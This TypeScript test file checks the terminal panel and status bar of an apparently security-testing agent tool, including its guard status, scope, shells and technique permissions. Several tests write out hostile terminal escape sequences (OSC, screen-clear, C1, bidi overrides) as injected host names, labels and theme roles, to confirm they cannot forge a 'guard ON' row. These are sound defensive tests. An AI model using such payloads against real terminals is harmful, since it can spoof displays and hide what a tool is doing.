  const longSt: PanelState = JSON.parse(JSON.stringify(stR)); longSt.cards[1].rows[0].label = "h".repeat(300); longSt.cards[0].right = "r".repeat(300);
  ok(renderRail(longSt, 36, 60, TH, U0, 1000).lines.every((l) => vlen(l) <= 36), "008-AC2: texto largo se trunca al ancho (36)");
  const r3 = renderRail(stR, 48, 60, TH, U0, 1000), p3 = r3.lines.map(plain);
  const gRow = (ls: string[]) => ls.find((l) => /^[› ]*[▾▸] GUARD\b/.test(l)) ?? "";
  ok(/^▾ GUARD {2,}ON$/.test(gRow(p3)) && p3.some((l) => /^▾ SCOPE {2,}2$/.test(l)), "008-AC3: expandida dibuja `▾ NOMBRE  conteo` alineado");
  ok(p3.some((l) => /^▸ CAMBIOS {2,}3 arch/.test(l)) && !p3.some((l) => l.includes("añadidas")), "008-AC3: CAMBIOS arranca colapsada con resumen");
  const r3b = renderRail(stR, 48, 60, TH, { open: { scope: false } }, 1000), p3b = r3b.lines.map(plain);
  ok(p3b.some((l) => /^▸ SCOPE {2,}2 hosts$/.test(l)) && !p3b.includes("  · 10.0.0.1"), "008-AC3: colapsada dibuja `▸ NOMBRE  resumen` en una fila");
  const strip = (ls: string[], id: string) => ls.filter((l) => !l.includes(id));
  ok(JSON.stringify(p3b.filter((l) => /^[▾▸] (GUARD|SHELLS|KB|SESIÓN)/.test(l))) === JSON.stringify(p3.filter((l) => /^[▾▸] (GUARD|SHELLS|KB|SESIÓN)/.test(l))), "008-AC3: colapsar una no altera las demás");
  const full = renderRail(stR, 48, 60, TH, U0, 1000).lines.length, tight = renderRail(stR, 48, Math.min(full - 3, 28), TH, U0, 1000);
  const pt = tight.lines.map(plain);
  ok(tight.lines.length <= Math.min(full - 3, 28) && /^▾ GUARD/.test(gRow(pt)) && pt.some((l) => l.startsWith("▸ SESIÓN")) && pt.some((l) => l.startsWith("▾ SCOPE")), "008-AC3: sin alto se auto-colapsa desde la última; GUARD y las primeras siguen abiertas");
  const tiny = renderRail(stR, 48, 9, TH, U0, 1000).lines.map(plain);
  ok(tiny.length <= 9 && tiny[0].startsWith("▾ GUARD") && tiny.slice(0, 5).some((l) => l.includes("modo")), "008-AC3: GUARD nunca cede por alto");
  const rtF = newRuntime(0); rtF.guard = { present: false, ok: false }; const stF = buildPanelState(rtF, {}, 1000);
  const pF = renderRail(stF, 48, 40, TH, { open: { guard: false } }, 1000).lines.map(plain);
  ok(/^▾ GUARD {2,}AUSENTE$/.test(gRow(pF)) && pF.some((l) => l.includes("modo")), "008-AC3: guard AUSENTE/FALLÓ no se puede colapsar");
  const rH = renderRail(stR, 48, 60, TH, U0, 1000);
  const hdr = rH.lines.map((l, i) => [i, plain(l)] as const).filter(([, l]) => /^[▾▸] /.test(l)).map(([i]) => i);
  ok(JSON.stringify(rH.hits.map((h) => h.row)) === JSON.stringify(hdr) && rH.hits.every((h) => h.action === "toggle"), "008-AC4: hits = exactamente las filas de encabezado, solo `toggle`");
  ok(rH.hits.every((h) => plain(rH.lines[h.row]).includes(stR.cards.find((c) => c.id === h.card)!.title)) && !rH.hits.some((h) => h.row === rH.hits[0].row + 1), "008-AC4: cada hit apunta a la card de su fila; una fila de cuerpo no tiene hit");
  ok(JSON.stringify(renderRail(stR, 48, 5, TH, U0, 1000).hits.map((h) => h.row)) === JSON.stringify(renderRail(stR, 48, 5, TH, U0, 1000).hits.filter((h) => h.row < 5).map((h) => h.row)) && renderRail(stR, 48, 5, TH, U0, 1000).hits.every((h) => h.row < 5), "008-AC4: ningún hit apunta fuera de las líneas dibujadas");
  const stOld = stR, fresh = renderRail(stOld, 48, 60, TH, U0, 1000 + 10_000).lines.map(plain), old = renderRail(stOld, 48, 60, TH, U0, 1000 + 10_001);
  ok(gRow(fresh).includes("ON") && !gRow(fresh).includes("guard ?"), "008-AC11: con 10 s exactos se muestra el valor");
  const po = old.lines.map(plain);
  const oldGHit = old.hits.find((h) => h.card === "guard")!;
  ok(/^▾ GUARD {2,}guard \?$/.test(po[oldGHit.row]) && !po.some((l) => /\bON\b/.test(l.split("DESTRUCT")[0]) && l.includes("guard") && l.includes("ON")), "008-AC11: con > 10 s `guard ?` reemplaza a ON");
  ok(old.lines[oldGHit.row].includes(TH.danger + "guard ?") && old.lines.some((l) => l.includes(TH.danger + "?")), "008-AC11: `guard ?` va en rol de alerta (danger)");
  ok(old.lines[oldGHit.row + 1].includes(TH.danger + "?") && plain(old.lines[oldGHit.row + 1]).trim().startsWith("? guard") && plain(old.lines[oldGHit.row + 1]).trim().endsWith("?"), "008-AC11: la fila guard caducada es glifo `?` en danger + valor `?` (sin el último valor)");
  const bigRt = newRuntime(0); bigRt.scope = Array.from({ length: 1000 }, (_, i) => `10.0.${i >> 8}.${i & 255}`);
  for (let i = 0; i < 1000; i++) registerShell(bigRt.shells, { name: `s${i}`, serverId: "s", sessionId: "$" + i, paneId: "%" + i, piSessionId: "p", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  const stB = buildPanelState(bigRt, {}, 1000);
  let reads = 0; const spy = (rows: PanelState["cards"][number]["rows"]) => new Proxy(rows, { get: (t, k, r) => { if (typeof k === "string" && /^\d+$/.test(k)) reads++; return Reflect.get(t, k, r); } });
  for (const c of stB.cards) c.rows = spy(c.rows);
  const rB = renderRail(stB, 48, 40, TH, U0, 1000), pB = rB.lines.map(plain);
  ok(rB.lines.length <= 40 && rB.lines.every((l) => vlen(l) <= 48) && pB.some((l) => l.includes("+994 más")) && pB.some((l) => /^▾ SCOPE {2,}1000$/.test(l)), "008-AC12: 1000 ítems → alto y ancho respetados, tope por card y total real en la cabecera");
  ok(reads <= 60, `008-AC12: el render lee como máximo el tope por card, no los 1000 ítems (${reads} lecturas)`);
  const empty = renderRail(buildPanelState(newRuntime(0), {}, 1000), 48, 40, TH, U0, 1000).lines.map(plain);
  ok(empty.some((l) => l.startsWith("▾ SCOPE") && !l.includes("undefined")) && empty.some((l) => l.includes("fail-closed")) && empty.length <= 40, "008-AC12: estado vacío (scope vacío, sin shells) dibuja sin desbordar");
  const rtE = newRuntime(0); rtE.guard = { present: true, ok: false }; registerShell(rtE.shells, { name: "x", serverId: "s", sessionId: "$1", paneId: "%1", piSessionId: "p", createdAt: 0, lastInteraction: 0, owner: "gekko-session" }); rtE.shells.shells[0].state = "error";
  const pE = renderRail(buildPanelState(rtE, {}, 1000), 36, 40, TH, U0, 1000).lines.map(plain);
  ok(/^▾ GUARD {2,}FALLÓ$/.test(gRow(pE)) && pE.some((l) => /x {2,}error/.test(l)) && pE.every((l) => [...l].length <= 36), "008-AC12: estado de error (guard FALLÓ, shell en error) legible y acotado");
  // AC20 (dibujo): el estado puede venir de un tercero, sin pasar por buildPanelState.
  const hostSt: PanelState = JSON.parse(JSON.stringify(stR));
  const E = "\x1b]0;pwn\x07\x1b[2J\x9b31m\u202e\r\n";
  hostSt.cards[0].title = "GUARD" + E; hostSt.cards[0].right = "ON" + E; hostSt.cards[0].summary = E;
  hostSt.cards[3].rows = [{ glyph: E + "X", role: "\x1b[2J", label: "sh" + E + "guard ON", value: E }, { glyph: "●", role: "__proto__", label: "h\rguard ON", value: "" }];
  hostSt.cards[1].rows[0].label = "10.0.0.1" + E + "guard ON";
  const hTheme: RailTheme = { ...TH, danger: "\x1b[2J", warn: "\x1b[31m\x1b[2J", dim: "\x1b]0;x\x07" };
  for (const ui of [U0, { open: { guard: false, shells: false, scope: false } }]) {
    const out = renderRail(hostSt, 48, 60, hTheme, ui, 1000).lines.join("\n");
    const left = out.replace(/\x1b\[(?:0|1|2|4|22|24)m/g, "").replace(/\x1b\[48;2;\d{1,3};\d{1,3};\d{1,3}m/g, "").replace(new RegExp(ROLE_RE.source.slice(1, -1), "g"), "");
    ok(!/[\x1b\x00-\x09\x0b-\x1f\x7f-\x9f\u202a-\u202e\u200b-\u200f]/.test(left), "008-AC20: toda secuencia ESC de la salida pertenece a la lista permitida; sin \\r, OSC, C1 ni bidi");
    ok(out.split("\n").every((l) => !/^\s*(guard ON|ON)\s*$/.test(plain(l))) && out.split("\n").length === renderRail(hostSt, 48, 60, hTheme, ui, 1000).lines.length, "008-AC20: un host/shell/archivo hostil no abre una fila `guard ON` falsa (una línea por fila)");
  }
  ok(!renderRail(hostSt, 48, 60, hTheme, U0, 1000).lines.join("").includes("\x1b[2J"), "008-AC20: un rol de tema hostil no se emite");

  // AC8/AC9/AC20 (tema, T3)
  const lum = (h: string): number => { const c = [1, 3, 5].map((i) => parseInt(h.slice(i, i + 2), 16) / 255).map((v) => (v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4)); return 0.2126 * c[0] + 0.7152 * c[1] + 0.0722 * c[2]; };
  const cr = (a: string, b: string): number => { const [x, y] = [lum(a), lum(b)].sort((p, q) => q - p); return (x + 0.05) / (y + 0.05); };
  const BG = { dark: ["#0D1117", "#1E1E1E", "#000000"], light: ["#FFFFFF", "#F6F8FA", "#FDF6E3"] } as const;
  const mk = (appearance: "dark" | "light", noColor: boolean, roles: Record<string, string>): PanelState => ({ ...stR, theme: { appearance, noColor, roles } });
  ok((["dark", "light"] as const).every((ap) => resolveTheme(mk(ap, false, {})).border === `\x1b[38;2;${[1, 3, 5].map((i) => parseInt(FALLBACK_HEX[ap].border.slice(i, i + 2), 16)).join(";")}m`), "008-AC9: sin roles, border sale de FALLBACK_HEX (exento del contraste)");
  for (const ap of ["dark", "light"] as const) {
    const th = resolveTheme(mk(ap, false, {}));
    for (const r of ["dim", "accent", "ok", "warn", "danger"]) {
      const m = /^\x1b\[38;2;(\d+);(\d+);(\d+)m$/.exec(th[r] ?? ""); const hex = m ? "#" + [m[1], m[2], m[3]].map((n) => (+n).toString(16).padStart(2, "0")).join("") : "";
      ok(!!m && hex.toLowerCase() === FALLBACK_HEX[ap][r].toLowerCase() && BG[ap].every((bg) => cr(hex, bg) >= 4.5), `008-AC9: paleta de respaldo ${ap} · ${r} con contraste >= 4.5:1 contra los fondos de referencia`);
    }
  }
  const dark = resolveTheme(mk("dark", false, {}));
  const styled = renderRail(stR, 48, 60, dark, U0, 1000);
  const gIdx = styled.hits[0].row;
  ok(styled.lines.some((l) => l.includes(dark.border + "───")) && styled.hits.every(({ row }) => vlen(styled.lines[row]) <= 48)
    && styled.lines[gIdx + 1].includes(dark.dim + "guard\x1b[0m") && plain(styled.lines[gIdx + 1]).trim().endsWith("ON") && JSON.stringify(styled.hits) === JSON.stringify(rH.hits),
    "008-AC9: separadores al ancho y etiquetas atenuadas sin desplazar los encabezados");
  const focused = renderRail(stR, 48, 60, {}, { open: {}, cursor: "scope" }, 1000);
  ok(focused.lines.filter(l => l.includes("\x1b[4m")).length === 1 && focused.lines[focused.hits[1].row].includes("\x1b[4m")
    && plain(focused.lines[focused.hits[1].row]).startsWith("› ▾ SCOPE") && JSON.stringify(focused.hits) === JSON.stringify(rH.hits),
    "008-AC7: sin color se marca y subraya únicamente el título del cursor y se conservan hits");
  const piTh = resolveTheme(mk("dark", false, { success: "\x1b[38;2;1;2;3m", warning: "\x1b[33m", error: "\x1b[38;5;196m", muted: "\x1b[90m", accent: "\x1b[2J" }));
  ok(piTh.ok === "\x1b[38;2;1;2;3m" && piTh.warn === "\x1b[33m" && piTh.danger === "\x1b[38;5;196m" && piTh.dim === "\x1b[90m", "008-AC9: los roles de Pi (success/warning/error/muted) se mapean a ok/warn/danger/dim");
  ok(piTh.accent === resolveTheme(mk("dark", false, {})).accent, "008-AC20: un rol hostil de tema cae a la paleta de respaldo, no se emite");
  const swA = renderRail(mk("dark", false, { success: "\x1b[38;2;1;2;3m" }), 48, 40, resolveTheme(mk("dark", false, { success: "\x1b[38;2;1;2;3m" })), U0, 1000).lines.join("");
  const swB = renderRail(mk("dark", false, { success: "\x1b[38;2;9;9;9m" }), 48, 40, resolveTheme(mk("dark", false, { success: "\x1b[38;2;9;9;9m" })), U0, 1000).lines.join("");
  ok(swA.includes("38;2;1;2;3m") && !swA.includes("38;2;9;9;9m") && swB.includes("38;2;9;9;9m") && !swB.includes("38;2;1;2;3m"), "008-AC9: si el JSON cambia de roles, el SGR del rail cambia (sin estado interno)");
  const lightTh = resolveTheme(mk("light", false, {}));
  ok(lightTh.accent !== resolveTheme(mk("dark", false, {})).accent, "008-AC9: appearance light elige la paleta clara");
  const nc = renderRail(mk("dark", true, { success: "\x1b[32m" }), 48, 40, resolveTheme(mk("dark", true, { success: "\x1b[32m" })), U0, 1000).lines;
  const ncOut = nc.join("\n");
  ok(Object.keys(resolveTheme(mk("dark", true, {}))).length === 0 && !/\x1b\[(?:3|4|9|38)/.test(ncOut) && !ncOut.replace(/\x1b\[(?:0|1|2|4|22|24)m/g, "").includes("\x1b"), "008-AC8: noColor -> el rail sale sin SGR de color");
  const ncp = nc.map(plain).join("\n");
  ok(/✓/.test(ncp) && /ON/.test(ncp) && /\?|✗|●|·/.test(ncp), "008-AC8: sin color el estado sigue distinguible por glifo y palabra");

  // ── T4: entradas (AC5, AC7, AC14, AC19) ──
  const pm = parseMouse("\x1b[<0;20;5M\x1b[<0;20;5m");
  ok(pm.events.length === 2 && pm.events[0].press && pm.events[0].x === 20 && pm.events[0].y === 5 && !pm.events[1].press && pm.rest === "", "008-AC5: SGR-1006 pulsación y suelta con coordenadas");
  const pa = parseMouse("\x1b[<0;20;5M\x1b[<0;2"), pb = parseMouse(pa.rest + "1;6m");
  ok(pa.events.length === 1 && pa.rest === "\x1b[<0;2" && pb.events.length === 1 && pb.events[0].x === 21 && !pb.events[0].press, "008-AC5: un evento partido entre dos lecturas se reensambla");
  let junkOk = true;
  for (const j of ["\x1b[<x", "\x1b[<0;1;", "abc\x1b", "\x1b[<0;1;2Z", "\x1b[<0;99999999;1M", "\x1b[<\x1b[<0;3;4M"]) { try { const r = parseMouse(j); junkOk &&= r.events.every((e) => e.x > 0) && r.rest.length < 24; } catch { junkOk = false; } }
  ok(junkOk && parseMouse("\x1b[<0;1;").events.length === 0 && parseMouse("\x1b[<x").rest === "" && parseMouse("\x1b[<0;99999999;1M").events.length === 0, "008-AC5: basura y secuencias truncadas se descartan sin lanzar");
  ok(parseMouse("\x1b[<" + "1;".repeat(40)).rest === "", "008-AC5: un prefijo sin cerrar que crece sin límite se descarta (el buffer no crece)");
  ok(parseMouse("\x1b[<2;1;1M\x1b[<64;1;1M\x1b[<0;7;8M").events.length === 1, "008-AC5: botón derecho y rueda se ignoran");
  ok(parseMouse("\x1b[<0;1;2M\x1b[<0;3;4M\x1b[<0;5").events.length === 2 && parseMouse("\x1b[<0;1;2M\x1b[<0;3;4M\x1b[<0;5").rest === "\x1b[<0;5", "008-AC5: dos eventos en un buffer más cola parcial");

  const rr = renderRail(stR, 48, 60, TH, U0, 1000);
  const idx = (id: string) => rr.hits.find((h) => h.card === id)!.row + 1;
  const open = (u: PanelUi, id: string) => u.open[id] ?? id !== "cambios";
  const u1 = toggleAt(stR, U0, rr.hits, idx("scope"));
  ok(u1.open.scope === false && toggleAt(stR, u1, rr.hits, idx("scope")).open.scope === true, "008-AC7: click en cabecera pliega y vuelve a abrir la card");
  ok(toggleAt(stR, U0, rr.hits, idx("scope") + 1) === U0 && toggleAt(stR, U0, rr.hits, 0) === U0 && toggleAt(stR, U0, rr.hits, 9999) === U0, "008-AC7: click fuera de una cabecera no cambia nada");
  const k1 = handleKey(stR, U0, "j");
  ok(k1.cursor === stR.cards[1].id && handleKey(stR, k1, "k").cursor === stR.cards[0].id && handleKey(stR, U0, "k").cursor === stR.cards[0].id, "008-AC7: j/k mueven el cursor y saturan en el extremo");
  ok(handleKey(stR, k1, "up").cursor === stR.cards[0].id && handleKey(stR, U0, "up").cursor === stR.cards[0].id, "008-AC7: up mueve el cursor hacia atrás como k y satura");
  const kN = stR.cards.reduce((u) => handleKey(stR, u, "down"), U0);
  ok(kN.cursor === stR.cards[stR.cards.length - 1].id && handleKey(stR, kN, "down").cursor === kN.cursor, "008-AC7: el cursor satura abajo");
  const ke = handleKey(stR, k1, "enter");
  ok(open(ke, stR.cards[1].id) === false && open(handleKey(stR, ke, "space"), stR.cards[1].id) === true, "008-AC7: enter/espacio alterna la card del cursor");
  const scopeNo = CARD_IDS.indexOf("scope") + 1;
  ok(open(handleKey(stR, U0, String(scopeNo)), "scope") === false, "008-AC7: 1-8 alterna la card de ese id fijo");
  ok(stR.cards.length === 8 && [3, 4, 5, 6, 7].every((n) => open(handleKey(stR, U0, String(n)), CARD_IDS[n - 1]) === !open(U0, CARD_IDS[n - 1]) && Object.keys(handleKey(stR, U0, String(n)).open).join() === CARD_IDS[n - 1]), "008-AC7: los dígitos 3-7 alternan sólo la card de su id fijo");
  const noKb: PanelState = { ...stR, cards: stR.cards.filter((c) => c.id !== "kb") };
  ok(handleKey(noKb, U0, String(CARD_IDS.indexOf("kb") + 1)) === U0, "008-AC7: una card no dibujada no hace nada");
  const kz = handleKey(stR, U0, "z");
  ok(stR.cards.every((c) => (c.pinned ? true : open(kz, c.id) === false)) && stR.cards.every((c) => open(handleKey(stR, kz, "a"), c.id)), "008-AC7: z colapsa todas y a expande todas");
  const bad2: PanelState = { ...stR, bar: { ...stR.bar, guard: "OFF" } };
  const gid = stR.cards.find((c) => c.pinned)!.id;
  ok(open(handleKey(bad2, U0, "z"), gid) && open(toggleAt(bad2, U0, renderRail(bad2, 48, 60, TH, U0, 1000).hits, 1), gid), "008-AC7: GUARD con guard distinto de ON no se pliega por tecla ni click");
  ok(handleKey(stR, U0, "x") === U0 && handleKey(stR, U0, "9") === U0, "008-AC7: otras teclas no cambian nada");

  const snap = JSON.stringify(stR), uiBefore = JSON.stringify(rtR);
  let outs: unknown[] = [];
  for (const k of ["j", "k", "enter", "space", "a", "z", "1", "5", "x"]) outs.push(handleKey(stR, U0, k));
  for (const y of [0, 1, 5, 99]) outs.push(toggleAt(stR, U0, rr.hits, y));
  ok(JSON.stringify(stR) === snap && JSON.stringify(rtR) === uiBefore && outs.every((o) => Object.keys(o as object).every((k) => k === "open" || k === "cursor") && Object.values((o as PanelUi).open).every((v) => typeof v === "boolean")), "008-AC14: los reductores devuelven solo {open,cursor} y no mutan estado ni runtime");

  ok(parseUi("{").open && Object.keys(parseUi("{").open).length === 0 && Object.keys(parseUi("null").open).length === 0 && Object.keys(parseUi('{"open":5}').open).length === 0 && Object.keys(parseUi("").open).length === 0, "008-AC19: panel.ui.json corrupto cae a los valores por defecto");
  const ui2 = parseUi(serializeUi({ open: { scope: false, cambios: true }, cursor: "kb" }));
  ok(ui2.open.scope === false && ui2.open.cambios === true && ui2.cursor === "kb", "008-AC19: el plegado sobrevive a serializar y releer");
  const ui3 = parseUi('{"open":{"scope":"no","evil":true,"kb":false},"cursor":"\\u001b[2J","extra":1}');
  ok(!("scope" in ui3.open) && !("evil" in ui3.open) && ui3.open.kb === false && ui3.cursor === undefined && !("extra" in ui3), "008-AC19: solo ids conocidos con booleano; el resto se descarta");

  // ── 008 T5: renderBar (AC10, AC13) + bindings (AC6-G) ──
  const rtBar = newRuntime(0); rtBar.turns = 7; rtBar.scope = ["10.0.0.1", "10.0.0.2"]; rtBar.lastBlock = "brute-force sin autorización";
  const stBar = (x: Record<string, unknown>, r = rtBar) => buildPanelState(r, { branch: "main", model: "deepseek-v4.1-flash", ctxPct: 42, ctxWindow: 200000, ...x } as any, 1000);
  const b80 = renderBar(stBar({}), 80, false);
  ok(!b80.includes("\n") && vlen(b80) <= 80 && b80.includes("DEFAULT") && b80.includes("guard ON") && b80.includes("scope 2") && b80.includes("shells 0") && b80.includes("✗ bloqueo"), "008-AC10: rail no dibujado a 80 cols → una fila con modo, guard, scope, shells y bloqueo");
  ok(!renderBar(stBar({}, newRuntime(0)), 80, false).includes("bloqueo") && renderBar(stBar({}, newRuntime(0)), 80, false).includes("guard ON"), "008-AC10: sin último bloqueo la barra no lleva la marca ✗ bloqueo");
  const stLong = stBar({ branch: "feature/" + "x".repeat(80), model: "m".repeat(80) });
  const bl = renderBar(stLong, 80, false);
  ok(vlen(bl) <= 80 && bl.includes("guard ON") && bl.includes("DEFAULT"), "008-AC10: con rama y modelo larguísimos el guard y el modo no desaparecen a 80 cols");
  const bc = renderBar(stBar({ model: "m".repeat(60) }), 120, false);
  ok(vlen(bc) <= 120 && bc.includes("…") && bc.includes("guard ON"), "008-AC10: el segmento que no cabe se recorta con … en vez de perderse");
  const rtBad = newRuntime(0); rtBad.guard = { present: false, ok: false };
  ok(renderBar(stBar({}, rtBad), 80, false).includes("guard AUSENTE") && renderBar(stBar({}, rtBad), 80, true).includes("guard AUSENTE"), "008-AC10: guard AUSENTE se ve en texto, con o sin rail");
  ok(vlen(renderBar(stBar({}), 12, false)) <= 12 && renderBar(stBar({}), 12, false).includes("guard"), "008-AC10: a 12 cols sigue en una fila y conserva el guard");
  const rAuto = renderBar(stBar({ auto: true }), 100, true), rNo = renderBar(stBar({ auto: false }), 100, true);
  ok(rAuto.includes("ctx 42%/200k (auto)") && rNo.includes("ctx 42%/200k") && !rNo.includes("(auto)"), "008-AC13: ctx % con ventana y (auto) solo si la compactación automática está activa");
  ok(rAuto.includes("main") && rAuto.includes("DEFAULT") && rAuto.includes("deepseek-v4.1-flash") && rAuto.includes("turno 7") && vlen(rAuto) <= 100, "008-AC13: rama, modo, modelo y turno en una fila ≤ ancho");
  ok(!rAuto.includes("scope") && !rAuto.includes("shells") && !rAuto.includes("guard") && !rAuto.includes("bloqueo"), "008-AC13: con el rail visible no repite lo de las cards (guard ON incluido)");
  ok(renderBar(stBar({ ctxPct: null, ctxWindow: null }), 100, true).includes("ctx ?"), "008-AC13: ctx desconocido se muestra como ?");
  const rh = renderBar(stBar({ branch: "x\x1b[2J\x9b31m\r\ny" }), 160, false, ["ext\x1b]0;p\x07 ok"]);
  ok(!/[\x00-\x1f\x7f-\x9f]/.test(rh) && rh.includes("ext"), "008-AC20: la barra no emite control de terminal de rama ni de estados de extensiones");
  ok(!/\x1b/.test(b80), "008-AC10: la barra va sin SGR (modo y guard legibles sin color)");
  // 001 panel-layout-and-headless, portado a la barra plegada a 80 cols: una fila, modo y guard en texto, turno visible
  ok(vlen(b80) <= 80 && b80.includes("DEFAULT") && b80.includes("guard") && b80.includes("turno 7"), "008-AC10: (spec 001 AC14 portado) una fila ≤80, modo/guard sin color, turno visible");

  const prevB = { MouseDown1Pane: "select-pane -t = ; send-keys -M", DoubleClick1Pane: "copy-mode -H ; send-keys -M", TripleClick1Pane: undefined };
  const bnd = sidebarBindings(prevB);
  ok(bnd.length === 3 && bnd.map((a) => a[3]).join() === "MouseDown1Pane,DoubleClick1Pane,TripleClick1Pane", "008-AC6: se generan los tres bindings (Down, Double, Triple)");
  ok(bnd.every((a) => a.includes("#{@gekko_sidebar}") && a.includes("send-keys -M") && a.slice(0, 3).join(" ") === "bind-key -T root"), "008-AC6: dentro del sidebar el click se reenvía sin mover el foco");
  ok(bnd[0][bnd[0].length - 1] === prevB.MouseDown1Pane && bnd[1][bnd[1].length - 1] === prevB.DoubleClick1Pane, "008-AC6: fuera del sidebar corre el comando previo tal cual (envuelve, no reemplaza)");
  ok(bnd[2][bnd[2].length - 1] === "send-keys -M", "008-AC6: tecla sin binding previo no gana rama 'else'");
  const stT = buildPanelState(newRuntime(0), {}, 1000), rrT = renderRail(stT, 48, 40, TH, U0, 1000);
  const hT = rrT.hits.find((h) => h.card === "scope")!;
  const uT = toggleAt(stT, U0, rrT.hits, hT.row + 1);
  ok(Object.keys(uT.open).join() === "scope" && uT.open.scope === false && toggleAt(stT, U0, rrT.hits, hT.row + 2) === U0, "008-AC6: el reductor alterna solo la card del encabezado y un click en una fila de cuerpo no cambia nada");

  // ── QA hardening T1–T5 (cada caso debe poder FALLAR; ver evidencia en tasks.md) ──
  const clone = (o: any): any => JSON.parse(JSON.stringify(o));
  const rej = (patch: (s: any) => void) => { const s = clone(withF) as any; patch(s); return !parsePanelState(JSON.stringify(s)).ok; };
  ok(rej((s) => { s.ts = "5000"; }) && rej((s) => { s.ts = null; }) && rej((s) => { delete s.ts; }), "008-AC1: rechaza ts que no es número (un ts string daría NaN y no caducaría nunca)");
  ok(rej((s) => { s.theme.appearance = "sepia"; }) && rej((s) => { s.theme.noColor = "no"; }) && rej((s) => { s.theme.roles = { a: 5 }; }) && rej((s) => { s.theme = null; }), "008-AC1: rechaza theme mal formado (appearance, noColor, roles no string)");
  ok(rej((s) => { s.cards = {}; }) && rej((s) => { s.cards[0].title = 5; }) && rej((s) => { s.cards[0].pinned = "yes"; }), "008-AC1: rechaza cards que no es arreglo o con title/pinned de tipo erróneo");
  ok(rej((s) => { s.cards[0].rows[0].glyph = 5; }) && rej((s) => { s.cards[0].rows = [null]; }) && rej((s) => { s.cards[0].rows[0].label = {}; }), "008-AC1: rechaza filas mal formadas (un glifo numérico llegaría a stripControl)");

  // AC2 pureza con timestamps reales (un Date.now() oculto o un contador por llamada cambian la salida)
  const stNow: PanelState = { ...clone(stR), ts: 1.7e12 }, p2 = [36, 48, 36, 36].map((w) => JSON.stringify(renderRail(stNow, w, 60, TH, U0, 1.7e12 + 1000)));
  ok(p2[0] === p2[2] && p2[0] === p2[3] && !p2[0].includes("guard ?") && p2[0].includes("ON"), "008-AC2: con ts reales y reloj inyectado la salida no depende de Date.now ni de llamadas previas");
  const longT: PanelState = clone(stR); longT.cards[0].title = "T".repeat(200); longT.cards[2].title = "U".repeat(200);
  ok(renderRail(longT, 36, 60, TH, U0, 1000).lines.every((l) => vlen(l) <= 36), "008-AC2: un título larguísimo se recorta en el encabezado");
  // ancho en celdas, no en code points (CJK/emoji ocupan 2); oráculo propio, independiente de vlen
  const wv = (l: string): number => [...plain(l)].reduce((n, ch) => n + (/[\u1100-\u115f\u2e80-\ua4cf\uac00-\ud7a3\u{1f300}-\u{1f64f}]/u.test(ch) ? 2 : 1), 0);
  const wideSt: PanelState = clone(stR); wideSt.cards[0].title = "日本語".repeat(30); wideSt.cards[1].rows[0].label = "😀".repeat(60); wideSt.cards[1].rows[0].glyph = "日"; wideSt.cards[0].right = "한글".repeat(30); wideSt.cards[1].rows[1].label = "한글".repeat(30);
  for (const W of [36, 48]) { const wl = renderRail(wideSt, W, 60, TH, U0, 1000).lines; ok(wl.every((l) => wv(l) <= W) && ["日", "😀", "한"].every((ch) => wl.some((l) => l.includes(ch))), `008-AC2: texto de doble ancho (CJK/hangul/emoji) se dibuja y no excede ${W} celdas`); }
  ok([0, 1, 2, 3].every((w) => renderRail(stR, w, 60, TH, U0, 1000).lines.every((l) => vlen(l) <= Math.max(1, w))), "008-AC2: con ancho 0-3 ninguna línea excede el ancho pedido");

  // AC3: FALLÓ no colapsa en el render; todas las cards dibujan nombre + conteo/resumen; TÉCNICAS completa
  const rtFa = newRuntime(0); rtFa.guard = { present: true, ok: false };
  ok(renderRail(buildPanelState(rtFa, {}, 1000), 48, 40, TH, { open: { guard: false } }, 1000).lines.map(plain).some((l) => l.includes("modo")), "008-AC3: guard FALLÓ no se puede colapsar (render)");
  for (const [nm, u] of [["expandida", U0], ["colapsada", handleKey(stR, U0, "z")]] as const) {
    const rx = renderRail(stR, 48, 60, TH, u, 1000);
    ok(rx.hits.length === stR.cards.length && rx.hits.every((h) => /^[▾▸] \S+ {2,}\S/.test(plain(rx.lines[h.row]))), `008-AC3: toda card ${nm} dibuja \`NOMBRE  conteo|resumen\` no vacío`);
  }
  const rtTq = newRuntime(0); rtTq.mode.effective = "aggressive"; rtTq.auth = [{ target: "*", action: "binary-upload", until: 5000 }];
  const stTq = buildPanelState(rtTq, {}, 1000), pTq = renderRail(stTq, 48, 60, TH, U0, 1000).lines.map(plain);
  ok(pTq.some((l) => /^▾ TÉCNICAS {2,}1 auto · 7 preguntan · 1 bloq/.test(l)) && !pTq.some((l) => l.includes("más")), "008-AC3: TÉCNICAS expandida lleva conteo `N auto · M preguntan` y no oculta filas");
  ok(renderRail(stTq, 48, 60, TH, { open: { tecnicas: false } }, 1000).lines.map(plain).some((l) => /^▸ TÉCNICAS {2,}✓ binary-upload$/.test(l)), "008-AC3: TÉCNICAS colapsada resume lo permitido");

  // AC6: argv exacto del if-shell
  ok(bnd.every((a) => a.slice(4, 9).join(" ") === "if-shell -F -t = #{@gekko_sidebar}"), "008-AC6: if-shell lleva -F y -t = (sin -F tmux ejecutaría el formato como comando)");

  // AC7: fronteras 1 y 8
  ok(open(handleKey(stR, U0, "1"), "guard") === false && open(handleKey(stR, U0, "8"), "cambios") === true && handleKey(stR, U0, "0") === U0, "008-AC7: las teclas 1 y 8 (fronteras) alternan GUARD y CAMBIOS; 0 no hace nada");

  // AC8: cada estado de TÉCNICAS/HALLAZGOS se distingue por glifo Y palabra sin color
  const ncT = (st: PanelState) => renderRail({ ...st, theme: { ...st.theme, noColor: true } }, 48, 80, resolveTheme({ ...st, theme: { ...st.theme, noColor: true } }), U0, 1000).lines.map(plain);
  const blk = (ls: string[], t: string) => { const i = ls.findIndex((l) => /^[▾▸] /.test(l) && l.includes(t)); const j = ls.findIndex((l, k) => k > i && (/^[▾▸] /.test(l) || /^[─·]+$/.test(l) || l === "")); return ls.slice(i + 1, j < 0 ? undefined : j); };
  const tq = blk(ncT(stTq), "TÉCNICAS"), hz = blk(ncT(stR), "HALLAZGOS");
  ok(tq.length >= 3 && tq.every((l) => /^  [✓?✗] [a-z0-9]/.test(l)) && new Set(tq.map((l) => l[2])).size === 3, "008-AC8: TÉCNICAS sin color distingue permitido/pregunta/bloqueado por glifo y palabra");
  ok(hz.length === 7 && hz.every((l) => /^  [✓?✗] [a-zñó ]+ {2,}\d+$/.test(l)) && new Set(hz.map((l) => l[2])).size === 3, "008-AC8: HALLAZGOS sin color distingue cada estado por glifo, palabra y número");

  // AC9: roles de Pi accent/dim/border
